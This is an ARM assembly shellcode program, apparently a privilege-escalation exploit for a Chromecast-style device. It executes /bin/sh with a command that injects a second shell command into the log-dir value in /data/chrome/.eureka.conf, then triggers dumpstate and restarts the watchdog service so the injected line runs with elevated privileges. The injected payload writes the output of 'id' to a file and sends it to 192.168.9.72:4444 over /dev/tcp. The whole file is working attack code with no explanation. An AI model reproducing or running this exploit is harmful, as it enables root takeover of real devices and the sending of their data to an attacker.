.arm
.syntax unified
.global _start
_start:
    adr r4, sh_path
    adr r5, dash_c
    adr r6, cmd
    sub sp, sp, #16
    str r4, [sp, #0]
    str r5, [sp, #4]
    str r6, [sp, #8]
    mov r0, #0
    str r0, [sp, #12]
    mov r0, r4
    mov r1, sp
    mov r2, #0
    mov r7, #11
    svc #0
    mov r7, #1
    svc #0
.balign 4
sh_path:
    .asciz "/bin/sh"
dash_c:
    .asciz "-c"
cmd:
    .asciz "mkdir -p /tmp/watchdog; echo \"\" >> /data/chrome/.eureka.conf; echo 'log-dir=/tmp; /bin/sh -c \"id > /data/chrome/root_id.txt; cat /data/chrome/root_id.txt > /dev/tcp/192.168.9.72/4444\" #' >> /data/chrome/.eureka.conf; /chrome/dumpstate -o /tmp/watchdog/watchdog.conf; setprop ctl.restart watchdog; killall -HUP watchdog; killall watchdog"
